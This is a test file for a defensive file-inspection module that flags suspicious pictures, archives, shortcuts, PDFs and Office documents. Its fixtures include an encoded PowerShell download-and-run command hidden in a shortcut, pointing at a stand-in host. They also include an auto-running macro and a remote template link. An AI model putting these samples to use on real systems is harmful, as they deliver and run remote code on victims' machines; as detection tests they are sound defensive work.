"""Static checks of files that are not Windows programs (edr/host/filetypes.py)."""
import base64
import io
import struct
import sys
import zipfile
import zlib
from pathlib import Path

import pytest
from PIL import Image

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))
sys.path.insert(0, str(Path(__file__).resolve().parent))
from edr.host import filetypes, static_analyzer  # noqa: E402
from test_endpoint_agent import _pe_bytes  # noqa: E402


def picture(kind, **options):
    stream = io.BytesIO()
    Image.effect_noise((64, 48), 80).convert("RGB").save(stream, kind, **options)
    return stream.getvalue()


def look(tmp_path, name, content, **kw):
    path = tmp_path / "sample.bin"
    path.write_bytes(content)
    found = filetypes.inspect(path, name, **kw)
    return found, {f["rule"] for f in found["findings"]}


def zipped(**members):
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, "w") as archive:
        for name, content in members.items():
            archive.writestr(name.replace("__", "."), content)
    return stream.getvalue()


def shortcut(target, arguments="", icon="", extra=b""):
    flags = 2 | 32 | 64 | 128
    base = target.encode("latin-1") + b"\0"
    info = struct.pack("<7I", 28 + len(base), 28, 1, 0, 28, 0, 0) + base
    texts = b"".join(struct.pack("<H", len(t)) + t.encode("utf-16-le") for t in (arguments, icon))
    head = b"L\0\0\0\x01\x14\x02\0" + b"\0" * 12 + struct.pack("<I", flags)
    return head.ljust(76, b"\0") + info + texts + b"\0\0\0\0" + extra


@pytest.mark.parametrize("kind, suffix", [("PNG", ".png"), ("JPEG", ".jpg"), ("GIF", ".gif"), ("WEBP", ".webp")])
def test_an_honest_picture_has_no_findings_and_a_preview(tmp_path, kind, suffix):
    found, rules = look(tmp_path, "photo" + suffix, picture(kind), preview_dir=tmp_path)
    assert found["kind"] == "picture" and rules == set() and found["verdict"] == "nothing_found"
    assert (tmp_path / "sample_preview.png").read_bytes().startswith(b"\x89PNG")
    assert not filetypes.can_run(tmp_path / "sample.bin", "photo" + suffix)


@pytest.mark.parametrize("kind", ["PNG", "JPEG"])
def test_a_program_behind_a_picture_is_found(tmp_path, kind):
    found, rules = look(tmp_path, "photo.jpg", picture(kind) + _pe_bytes(b"\xff\xd9 IEND"))
    assert "picture_with_payload" in rules and found["verdict"] == "suspicious"
    _, rules = look(tmp_path, "photo.jpg", picture(kind) + picture("JPEG"))
    assert rules == {"data_after_picture"}              # what phones do costs nothing
    assert look(tmp_path, "photo.jpg", picture(kind) + picture("JPEG"))[0]["score"] == 0


def test_a_picture_that_is_a_script_and_a_damaged_one(tmp_path):
    assert "not_a_picture" in look(tmp_path, "a.png", b"<script>evil()</script>")[1]
    assert look(tmp_path, "a.png", picture("PNG")[:200])[1] >= {"picture_not_closed"}


def test_archive_contents_are_listed_hashed_and_handed_over(tmp_path):
    program = _pe_bytes(b"inner")
    found, rules = look(tmp_path, "invoice.zip", zipped(**{"invoice__pdf__exe": program, "readme__txt": b"hi"}))
    assert {"disguised_member", "program_inside"} <= rules and found["score"] >= filetypes.SUSPICIOUS
    assert [c["name"] for c in found["contents"]] == ["invoice.pdf.exe", "readme.txt"]
    assert all(len(c["sha256"]) == 64 for c in found["contents"])
    assert found["programs"][0]["data"] == program
    found, rules = look(tmp_path, "letters.zip", zipped(letter__txt=b"dear"))
    assert rules == set()


def test_an_archive_bomb_is_not_unpacked(tmp_path, monkeypatch):
    monkeypatch.setattr(zipfile.ZipFile, "read", lambda *_: 1 / 0)
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("zeros.txt", b"0" * 5_000_000)
    data = stream.getvalue().replace(struct.pack("<I", 5_000_000), struct.pack("<I", 0xFFFFFF00))
    found, rules = look(tmp_path, "a.zip", data)
    assert rules == {"bomb"} and found["contents"] == []


def test_a_shortcut_that_hides_a_command(tmp_path):
    secret = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://bad.invalid/x')"
                              .encode("utf-16-le")).decode()
    found, rules = look(tmp_path, "CV.lnk", shortcut(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        " " * 260 + f"-w hidden -enc {secret}", r"C:\Program Files\Adobe\acro32.exe"))
    assert {"shortcut_to_interpreter", "hidden_arguments", "borrowed_icon", "encoded_command",
            "hidden_command"} <= rules
    assert "http://bad.invalid/x" in found["addresses"][0] and found["score"] == 100
    assert filetypes.can_run(tmp_path / "sample.bin", "CV.lnk")
    _, rules = look(tmp_path, "Notes.lnk", shortcut(r"C:\Windows\notepad.exe", "todo.txt"))
    assert rules == set()


def test_pdf_with_a_script_in_a_compressed_part(tmp_path):
    hidden = zlib.compress(b"<< /S /JavaScript /JS (app.alert(1)) >>")
    body = b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R >> endobj\nstream\n" + hidden + b"\nendstream"
    assert "pdf_script" in look(tmp_path, "a.pdf", body)[1]
    assert look(tmp_path, "a.pdf", b"%PDF-1.7\n/Type /Page\n")[1] == set()


def test_office_macros_and_remote_templates(tmp_path):
    rels = (b'<Relationships><Relationship Type="x/attachedTemplate" Target="http://bad.invalid/t.dotm" '
            b'TargetMode="External"/></Relationships>')
    content = zipped(**{"[Content_Types]__xml": b"", "word/_rels/settings__xml__rels": rels,
                        "word/vbaProject__bin": b"Sub AutoOpen() CreateObject(\"WScript.Shell\")"})
    found, rules = look(tmp_path, "a.docm", content)
    assert {"macros", "macro_autostart", "macro_runs_programs", "remote_template"} == rules
    assert found["kind"] == "document" and found["addresses"] == ["http://bad.invalid/t.dotm"]


def test_broken_files_never_stop_the_analysis(tmp_path):
    for name, content in (("a.zip", b"PK\x03\x04junk"), ("a.lnk", b"L\0\0\0\x01\x14\x02\0" + b"\xff" * 90),
                          ("a.jpg", b"\xff\xd8\xff\xe0\xff\xff"), ("a.txt", b"hello")):
        assert look(tmp_path, name, content)[0]["verdict"] in ("nothing_found", "suspicious")


def test_known_malware_inside_an_archive_counts_for_the_archive(tmp_path, monkeypatch):
    sample = tmp_path / "sample.bin"
    sample.write_bytes(zipped(setup__exe=_pe_bytes(b"x")))
    heard = {"status": "complete", "verdict": "malicious", "families": ["Zeus"], "score": 100,
             "answers": [{"service": "VirusTotal", "id": "virustotal", "verdict": "malicious", "summary": "60/70"}]}
    monkeypatch.setattr(static_analyzer, "analyze_sample_cli", lambda *_a, **_k: {
        "status": "complete", "score": 12, "verdict": "benign", "reason": None, "artifacts_dir": ""})
    monkeypatch.setattr(static_analyzer, "check_signature", lambda _p: None)
    monkeypatch.setattr(static_analyzer.threat_intel, "lookup", lambda path, *_a: heard
                        if Path(path) != sample else {"status": "complete", "verdict": "unknown", "answers": []})
    result = static_analyzer.analyze(sample, {"mode": "cli", "threat_intel": True}, "tools.zip")
    assert result["verdict"] == "suspicious" and result["threat_intel"]["verdict"] == "malicious"
    assert "inside: setup.exe" in result["threat_intel"]["answers"][0]["summary"]
    assert result["file_checks"]["programs"][0]["score"] == 12
